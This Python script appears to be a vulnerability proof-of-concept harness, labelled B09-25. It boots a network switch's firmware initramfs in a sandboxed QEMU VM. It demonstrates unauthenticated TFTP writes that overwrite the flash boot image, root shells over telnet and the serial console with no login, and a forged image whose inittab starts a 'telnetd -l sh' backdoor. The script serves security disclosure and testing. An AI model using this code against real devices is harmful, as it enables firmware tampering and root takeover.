#!/usr/bin/env python3
"""B09-25 full-system PoCs, one QEMU VM per run.

VM:   qemu-system-arm -M virt -cpu cortex-a15 -accel tcg, Linux 6.12 BE8 kernel built by the Codex pass
      (emulation_evidence/virt-be.zImage).  The stock harness (emu_boot_probe.py) cannot run this firmware
      (ARM BE8), and the vendor kernel has no driver for the QEMU virt board, so the vendor zImage is not
      booted; its initramfs is.  The whole run happens in `unshare -Urn` (loopback-only network namespace).

--scenario stack (default)
      Boot the unmodified vendor R1.0 initramfs + a 2-file /lab overlay (rdinit=/lab/start).  /lab/start only
      creates /dev/mtd4 and then execs the vendor /init; /lab/poc.sh configures the emulated eth0, waits for
      the vendor init, records the listeners, runs the vendor /etc/server.sh and /etc/slave.sh unchanged and
      reports the state after the host-side PoC.
      Host: TFTP put + read-back of mnt/flash/poc_b0925.txt and an overwrite of the existing mnt/flash/nos.img
      (stand-in for the boot image) through udpsvd/tftpd -c, a telnet session that sends `id` without any
      login, and `id` on the serial console (inittab `console::respawn:-/bin/sh`).

--scenario forged
      Boot the initramfs carried by the forged image (forge_image.py, then unpack_fw.py --img ... --work <dir>
      --rev R1) with the vendor /init; the only lab file (/lab/start) sets up eth0.  The attacker's inittab
      line runs the attacker script once per boot; it prints a marker on the console and starts
      `telnetd -l sh -p 2323`.  Host: telnet to guest 2323 and run `id` plus a marker file read.

usage: vm_poc.py --work <_work> [--rev R1] [--scenario stack|forged]
"""
import argparse, hashlib, os, re, shlex, socket, struct, subprocess, sys, threading, time
from pathlib import Path

START = """#!/bin/sh
export PATH=/sbin:/bin:/usr/sbin:/usr/bin
cd /
# Extra RAM MTD for the firmware UBIFS initialization before mdev runs (as in the Codex pass).
[ -c /dev/mtd4 ] || mknod /dev/mtd4 c 90 8
echo '==== LAB: start PoC observer, exec original /init ===='
/bin/sh /lab/poc.sh </dev/null >/dev/console 2>&1 &
exec /init
"""

START_FORGED = """#!/bin/sh
export PATH=/sbin:/bin:/usr/sbin:/usr/bin
cd /
[ -c /dev/mtd4 ] || mknod /dev/mtd4 c 90 8
ifconfig eth0 10.0.2.15 netmask 255.255.255.0 up
echo '==== LAB: eth0 configured by the harness, exec /init of the image under test ===='
exec /init
"""

POC = """#!/bin/sh
export PATH=/sbin:/bin:/usr/sbin:/usr/bin
cd /
ifconfig eth0 10.0.2.15 netmask 255.255.255.0 up
n=0
while [ "$n" -lt 45 ]; do
    if pidof nos >/dev/null 2>&1; then break; fi
    n=$((n+1))
    sleep 1
done
sleep 5
echo '==== LAB A: listeners after the vendor boot only (inittab -> init.sh -> profile) ===='
netstat -lntu
ps | grep -E 'telnetd|tftpd|udpsvd|udhcpd' | grep -v grep
echo "(end of A)"
echo '==== LAB B: server.sh:29 test "ps | grep telnetd" repeated 2 times (rc 0 = match) ===='
n=0
while [ "$n" -lt 2 ]; do
    ps | grep "telnetd"
    echo "grep rc=$?"
    n=$((n+1))
done
echo '==== LAB C: sh /etc/server.sh (vendor script, unmodified) ===='
sh /etc/server.sh
sleep 3
netstat -lntu
ps | grep -E 'telnetd|tftpd|udpsvd|udhcpd' | grep -v grep
echo '==== LAB D: sh /etc/slave.sh (vendor script, unmodified) ===='
sh /etc/slave.sh
sleep 3
netstat -lntu
ps | grep -E 'telnetd|tftpd|udpsvd|udhcpd' | grep -v grep
echo '==== LAB E: stand-in boot image in /mnt/flash (server.sh:13 serves /mnt/flash/$boot_img) ===='
dd if=/dev/zero of=/mnt/flash/nos.img bs=1024 count=64 2>/dev/null
md5sum /mnt/flash/nos.img
sleep 60
echo '==== LAB F: state after the host PoC ===='
ls -la /mnt/flash/
md5sum /mnt/flash/poc_b0925.txt /mnt/flash/nos.img
echo '==== LAB DONE ===='
"""

PAYLOAD = ('B09-25 PoC file written through the unauthenticated TFTP server of /etc/server.sh\n' * 3).encode()
IMAGE_PAYLOAD = (b'FORGED-IMAGE-BLOCK %06d - written over the existing boot image file by the B09-25 PoC\n' % 0
                 + b''.join(b'FORGED-IMAGE-BLOCK %06d\n' % i for i in range(1, 1200)))[:24600]
KERNEL_SHA = 'be0d53396c80eb6734446ae64389911ccc8203a3de9db196aacee6c41da53744'
LOG = []


def cpio_newc(entries):
    out = bytearray()
    ino = 0xC0DE0000
    for name, mode, data in entries:
        ino += 1
        nb = name.encode() + b'\0'
        fields = [ino, mode, 0, 0, 1, 0, len(data), 0, 0, 0, 0, len(nb), 0]
        hdr = b'070701' + b''.join(b'%08X' % f for f in fields) + nb
        out += hdr + b'\0' * (-len(hdr) % 4) + data + b'\0' * (-len(data) % 4)
    nb = b'TRAILER!!!\0'
    out += b'070701' + b''.join(b'%08X' % f for f in [0, 0, 0, 0, 1, 0, 0, 0, 0, 0, 0, len(nb), 0]) + nb + b'\0' * 4
    return bytes(out)


def cpio_entries(blob):
    p, n = 0, 0
    while True:
        assert blob[p:p + 6] == b'070701'
        size, ns = int(blob[p + 54:p + 62], 16), int(blob[p + 94:p + 102], 16)
        if blob[p + 110:p + 110 + ns - 1] == b'TRAILER!!!':
            return n
        n += 1
        p = ((p + 110 + ns + 3) & ~3) + ((size + 3) & ~3)


def log(line):
    line = line.rstrip('\n')
    assert len(line) <= 118, 'line too long (%d): %s' % (len(line), line[:60])
    LOG.append(line)
    print(line, flush=True)


class Console:
    def __init__(self, port, logfile):
        self.buf = bytearray()
        self.lock = threading.Lock()
        self.logf = open(logfile, 'wb')
        for _ in range(300):
            try:
                self.s = socket.create_connection(('127.0.0.1', port), timeout=1)
                break
            except OSError:
                time.sleep(0.05)
        else:
            raise SystemExit('serial socket never came up')
        self.s.settimeout(0.5)
        threading.Thread(target=self._reader, daemon=True).start()

    def _reader(self):
        while True:
            try:
                c = self.s.recv(65536)
            except socket.timeout:
                continue
            except OSError:
                return
            if not c:
                return
            with self.lock:
                self.buf += c
                self.logf.write(c)
                self.logf.flush()

    def text(self):
        with self.lock:
            return bytes(self.buf).decode('latin1')

    def wait(self, marker, timeout):
        end = time.time() + timeout
        while time.time() < end:
            if marker in self.text():
                return time.time()
            time.sleep(0.25)
        return None

    def send(self, s):
        self.s.sendall(s.encode())


def tftp_put(host, port, name, data):
    """WRQ + DATA blocks through the guest's udpsvd/tftpd -c, one ACK per block."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(8)
    wrq = struct.pack('>H', 2) + name.encode() + b'\0octet\0'
    peer, acked = None, None
    for _ in range(3):
        s.sendto(wrq, (host, port))
        try:
            p, peer = s.recvfrom(2048)
        except socket.timeout:
            continue
        if p[:2] == b'\0\4':
            acked = struct.unpack('>H', p[2:4])[0]
            break
    if acked != 0:
        raise SystemExit('TFTP WRQ not acknowledged: %r' % (acked,))
    blocks = [data[i:i + 512] for i in range(0, len(data), 512)]
    if len(blocks[-1]) == 512:
        blocks.append(b'')                              # a final short block marks the end of the file
    for n, chunk in enumerate(blocks, 1):
        p = b''
        for _ in range(4):                              # standard TFTP retransmission
            s.sendto(struct.pack('>HH', 3, n) + chunk, peer)
            try:
                p, _ = s.recvfrom(2048)
                break
            except socket.timeout:
                continue
        if p[:4] != struct.pack('>HH', 4, n):
            raise SystemExit('TFTP DATA block %d not acknowledged: %r' % (n, p[:16]))
    s.close()
    log('  WRQ %-s: %d DATA block(s) written, ACK 0 .. %d received' % (name, len(blocks), len(blocks)))
    log('  host md5 of the sent data (%d bytes): %s' % (len(data), hashlib.md5(data).hexdigest()))


def tftp_get(host, port, name):
    """RRQ from a fresh UDP socket (udpsvd serves every new client port with a new tftpd process)."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(6)
    req = struct.pack('>H', 1) + name.encode() + b'\0octet\0'
    p = b''
    for _ in range(4):
        s.sendto(req, (host, port))
        try:
            p, peer = s.recvfrom(65536)
            break
        except socket.timeout:
            continue
    s.close()
    return p


def telnet_cmd(host, port, command, marker):
    """Open a telnet session, refuse every option negotiation, send one command line and collect the
    output until the marker has appeared twice (echoed command line + command output)."""
    s = socket.create_connection((host, port), timeout=8)
    s.settimeout(1.0)
    out = bytearray()
    t0 = time.time()
    sent = False
    while time.time() - t0 < 40:
        try:
            c = s.recv(4096)
        except socket.timeout:
            c = b''
        if c == b'' and not sent and time.time() - t0 > 2.5:
            s.sendall(command + b'\n')
            sent = True
        if not c:
            if sent and bytes(out).count(marker) >= 2:
                break
            continue
        i = 0
        while i < len(c):
            if c[i] == 255 and i + 1 < len(c):
                op = c[i + 1]
                if op in (251, 252, 253, 254) and i + 2 < len(c):      # WILL/WONT/DO/DONT
                    s.sendall(bytes([255, 254 if op == 253 else 252, c[i + 2]]))
                    i += 3
                    continue
                if op == 250:                                           # SB ... IAC SE
                    j = c.find(b'\xff\xf0', i)
                    i = (j + 2) if j != -1 else len(c)
                    continue
                i += 2
                continue
            out.append(c[i])
            i += 1
        if sent and bytes(out).count(marker) >= 2:
            break
    s.close()
    return bytes(out).decode('latin1')


def clean_lines(ses, limit):
    return [l for l in ses.replace('\r', '').split('\n') if l.strip() and l.strip() != '/ #'][:limit]


def run_stack(con, work, a, t0, t_telnet, t_tftp):
    time.sleep(2)
    log('reached  : "==== LAB E" (vendor boot, sh /etc/server.sh, sh /etc/slave.sh done) after %.1f s' % (time.time() - t0))
    # 1) TFTP upload into the flash file system, then read-back through a second TFTP session
    log('PoC 1    : host TFTP client -> 127.0.0.1:%d/udp = guest 69 (udpsvd tftpd -c /, server.sh:22)' % t_tftp)
    try:
        tftp_put('127.0.0.1', t_tftp, 'mnt/flash/poc_b0925.txt', PAYLOAD)
        p = tftp_get('127.0.0.1', t_tftp, 'mnt/flash/poc_b0925.txt')
        if p[:2] == b'\0\3':
            log('  RRQ mnt/flash/poc_b0925.txt -> DATA block 1, %d bytes, identical to the sent data: %s'
                % (len(p[4:]), p[4:] == PAYLOAD))
        else:
            log('  RRQ mnt/flash/poc_b0925.txt -> %s' % ('error reply %r' % p[:8] if p else 'no answer'))
    except (SystemExit, OSError) as e:
        log('  TFTP step failed: %s' % e)
    log('PoC 1b   : host TFTP client overwrites the EXISTING file mnt/flash/nos.img (boot images live in /mnt/flash)')
    try:
        tftp_put('127.0.0.1', t_tftp, 'mnt/flash/nos.img', IMAGE_PAYLOAD)
    except (SystemExit, OSError) as e:
        log('  TFTP step failed: %s' % e)
    # 2) telnet without login
    log('PoC 2    : host telnet client -> 127.0.0.1:%d = guest 23 (telnetd -l sh, slave.sh:31)' % t_telnet)
    try:
        ses = telnet_cmd('127.0.0.1', t_telnet, b'id; md5sum /mnt/flash/poc_b0925.txt; echo TELNET_DONE', b'TELNET_DONE')
    except OSError as e:
        ses = ''
        log('  telnet step failed: %s' % e)
    for l in clean_lines(ses, 4):
        log('  | ' + l[:110])
    log('  login/password prompts seen: %d   "uid=0" seen: %s   md5 of the uploaded file seen: %s' % (
        sum(ses.lower().count(w) for w in ('login:', 'password')), 'uid=0' in ses,
        hashlib.md5(PAYLOAD).hexdigest() in ses))
    # 3) serial console shell from inittab
    log('PoC 3    : serial console (inittab:2 console::respawn:-/bin/sh): send "id; echo CONS_END"')
    before = len(con.text())
    con.send('echo CONS_END_1; id; echo CONS_END_2\n')
    if con.wait('CONS_END_2', 20) is None:
        log('  (console did not echo a command result within 20 s)')
    else:
        time.sleep(1.5)
        for l in [l for l in con.text()[before:].replace('\r', '').split('\n') if 'uid=' in l or 'CONS_END' in l][:3]:
            log('  | ' + l[:110])
    if con.wait('==== LAB DONE ====', 120) is None:
        raise SystemExit('LAB DONE marker not reached')
    time.sleep(1)
    text = re.sub(r'\x1b\[[0-9;]*m', '', con.text().replace('\r', ''))   # busybox colour escapes in ls output
    a_i, d_i = text.index('==== LAB A'), text.index('==== LAB DONE')
    for l in text[a_i:d_i].split('\n'):
        l = l[4:] if l.startswith('/ # ') else l          # drop a prompt in front of the line
        if l.strip():
            log('  | ' + l[:110])
    return text


def run_forged(con, work, a, t0, t_att):
    time.sleep(3)
    text = re.sub(r'\x1b\[[0-9;]*m', '', con.text().replace('\r', ''))
    lines = text.split('\n')
    k = next(i for i, l in enumerate(lines) if 'ATTACKER-IMAGE-RAN' in l)
    root = work / a.rev / 'rootfs'
    log('forged    : only two files of the stock initramfs differ (forge_image.py), as extracted by unpack_fw.py:')
    for l in (root / 'etc/inittab').read_text().split('\n')[:3]:
        log('  etc/inittab      %s' % l)
    slave = (root / 'etc/slave.sh').read_text().split('\n')
    for n, l in enumerate(slave[:6], 1):
        log('  etc/slave.sh:%d   %s' % (n, l))
    log('  etc/slave.sh:7    %s... (%d "#" characters keep the size of the vendor script)' % (slave[6][:8], len(slave[6])))
    log('console   : vendor boot, then the attacker script run by init (::once):')
    for l in [l for l in lines[max(0, k - 3):k + 5] if l.strip()]:
        log('  | ' + l.lstrip()[:110])
    t = time.time() - t0
    log('marker    : "ATTACKER-IMAGE-RAN uid=0" on the console %.1f s after QEMU start' % t)
    time.sleep(4)
    log('PoC       : host telnet client -> 127.0.0.1:%d = guest 2323 (telnetd -l sh started by the attacker script)'
        % t_att)
    ses = telnet_cmd('127.0.0.1', t_att, b'id; cat /tmp/b0925_attacker_marker; echo FORGED_DONE', b'FORGED_DONE')
    for l in clean_lines(ses, 4):
        log('  | ' + l[:110])
    log('  login/password prompts seen: %d   "uid=0" seen: %s   marker file seen: %s' % (
        sum(ses.lower().count(w) for w in ('login:', 'password')), 'uid=0' in ses,
        'forged by the B09-25 PoC' in ses))
    return text


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--work', required=True)
    ap.add_argument('--rev', default='R1')
    ap.add_argument('--scenario', choices=['stack', 'forged'], default='stack')
    a = ap.parse_args()
    if os.environ.get('B09_NS') != '1':
        os.environ['B09_NS'] = '1'
        os.execvp('unshare', ['unshare', '-Urn', '--fork', '--kill-child', 'sh', '-c',
                              'ip link set lo up && exec "$@"', 'sh'] + [sys.executable, '-I'] + sys.argv)
    work = Path(a.work).resolve()
    out = work / 'emu'
    out.mkdir(exist_ok=True)
    tag = '%s-%s' % (a.rev, a.scenario)
    kernel = out / 'virt-be.zImage'
    if not kernel.exists():                         # Linux 6.12 BE8 kernel built by the Codex pass
        import shutil
        shutil.copyfile(Path(__file__).resolve().parent.parent.parent / 'emulation_evidence' / 'virt-be.zImage', kernel)
    assert hashlib.sha256(kernel.read_bytes()).hexdigest() == KERNEL_SHA
    root_cpio = (work / a.rev / 'root.cpio').read_bytes()
    overlay = [('lab', 0o040755, b''), ('lab/start', 0o100755, (START if a.scenario == 'stack' else START_FORGED).encode())]
    if a.scenario == 'stack':
        overlay.append(('lab/poc.sh', 0o100755, POC.encode()))
    initrd = out / ('initrd-%s.cpio' % tag)
    initrd.write_bytes(root_cpio + cpio_newc(overlay))
    t_telnet, t_tftp, t_att, t_serial = 23023, 23069, 23232, 23399
    fwd = ['hostfwd=tcp:127.0.0.1:%d-10.0.2.15:23' % t_telnet, 'hostfwd=udp:127.0.0.1:%d-10.0.2.15:69' % t_tftp] \
        if a.scenario == 'stack' else ['hostfwd=tcp:127.0.0.1:%d-10.0.2.15:2323' % t_att]
    argv = ['qemu-system-arm', '-name', 'B09-25-%s-poc' % tag, '-machine', 'virt,highmem=off', '-accel', 'tcg',
            '-cpu', 'cortex-a15', '-m', '768M', '-smp', '1', '-nodefaults', '-display', 'none', '-monitor', 'none',
            '-no-reboot', '-serial', 'tcp:127.0.0.1:%d,server=on,wait=on' % t_serial,
            '-netdev', 'user,id=lan,ipv6=off,net=10.0.2.0/24,' + ','.join(fwd),
            '-device', 'virtio-net-device,netdev=lan,mac=52:54:00:09:25:01',
            '-kernel', str(kernel), '-initrd', str(initrd),
            '-append', 'console=ttyAMA0,115200 earlycon=pl011,0x09000000 loglevel=7 panic=-1 rootfstype=ramfs '
            'mtdparts="mtdram test device:1m(boot),1m(env),2m(config),16m(flash),-(ubifs)" rdinit=/lab/start']
    (out / ('qemu-%s.cmd' % tag)).write_text(shlex.join(argv) + '\n')
    qlog = open(out / ('qemu-%s.log' % tag), 'wb')
    t0 = time.time()
    p = subprocess.Popen(argv, stdin=subprocess.DEVNULL, stdout=qlog, stderr=subprocess.STDOUT)
    try:
        con = Console(t_serial, out / ('console-%s.log' % tag))
        marker = '==== LAB E' if a.scenario == 'stack' else 'ATTACKER-IMAGE-RAN'
        if con.wait(marker, 240) is None:
            raise SystemExit('"%s" marker not reached' % marker)
        t_c = time.time() - t0
        ver = subprocess.run([argv[0], '--version'], capture_output=True, text=True).stdout.splitlines()[0]
        log('VM       : %s, %s, tcg, cortex-a15, 768M, -M virt' % (argv[0], ver.split(' version ')[1]))
        if a.scenario == 'stack':
            log('guest    : vendor %s initramfs (%d entries, root.cpio sha256 %s) + /lab/start, /lab/poc.sh'
                % (a.rev, cpio_entries(root_cpio), hashlib.sha256(root_cpio).hexdigest()[:16]))
            log('scenario : unmodified vendor boot, then the vendor /etc/server.sh and /etc/slave.sh run as is')
            root = work / a.rev / 'rootfs'
            script = {n: (root / 'etc' / n).read_text().split('\n') for n in ('server.sh', 'slave.sh', 'inittab')}
            log('vendor    : lines of the stock initramfs scripts (real file lines):')
            for n, ln in (('server.sh', 11), ('server.sh', 22), ('server.sh', 29), ('server.sh', 30),
                          ('slave.sh', 30), ('slave.sh', 31), ('inittab', 2)):
                log('  %-16s %2d  %s' % ('etc/' + n + ':', ln, script[n][ln - 1]))
        else:
            log('guest    : initramfs of the forged image, %d entries, root.cpio sha256 %s + /lab/start'
                % (cpio_entries(root_cpio), hashlib.sha256(root_cpio).hexdigest()[:16]))
            img = next((work / 'fw').glob('*/SNR-S2990X-24FQ_%s.0_*.img' % a.rev))
            log('image    : %s (%d bytes) sha256 %s' % (img.name, img.stat().st_size,
                                                        hashlib.sha256(img.read_bytes()).hexdigest()[:16]))
            log('scenario : vendor /init and vendor /etc/init.sh as they are in the forged image')
        log('kernel   : Linux 6.12 BE8 built in the Codex pass (virt-be.zImage sha256 %s)' % KERNEL_SHA[:16])
        log('boot     : "%s" on the serial console %.1f s after QEMU start' % (marker, t_c))
        text = (run_stack(con, work, a, t0, t_telnet, t_tftp) if a.scenario == 'stack'
                else run_forged(con, work, a, t0, t_att))
        boot = re.sub(r'\x1b\[[0-9;]*m', '', con.text().replace('\r', ''))
        pick = [l for l in boot.split('\n') if 'invalid module format' in l][:1] + \
               [l for l in boot.split('\n') if ('init fail' in l or 'init error' in l or 'signal 11' in l)]
        if a.scenario == 'stack':
            # why the vendor update chain (CLI/Web/SNMP copy -> gate) cannot be driven in this VM:
            # the NOS daemon that hosts it dies during board initialisation (no Broadcom drivers)
            log('PoC 4    : vendor NOS daemon started by /etc/profile in this VM: serial console lines')
            for l in pick[:8]:
                log('  | ' + l.split('/ #')[0][:110])
        log('finished  : total %.1f s' % (time.time() - t0))
        (out / ('transcript-%s.txt' % tag)).write_text('\n'.join(LOG) + '\n')
    finally:
        if p.poll() is None:
            p.terminate()
            try:
                p.wait(10)
            except subprocess.TimeoutExpired:
                p.kill()
                p.wait()
        qlog.close()
        left = subprocess.run(['pgrep', '-a', 'qemu-system'], capture_output=True, text=True).stdout
        print('qemu-system processes of this VM left: %d' % len([l for l in left.splitlines() if 'B09-25-' in l]),
              flush=True)
    return 0


if __name__ == '__main__':
    sys.exit(main())
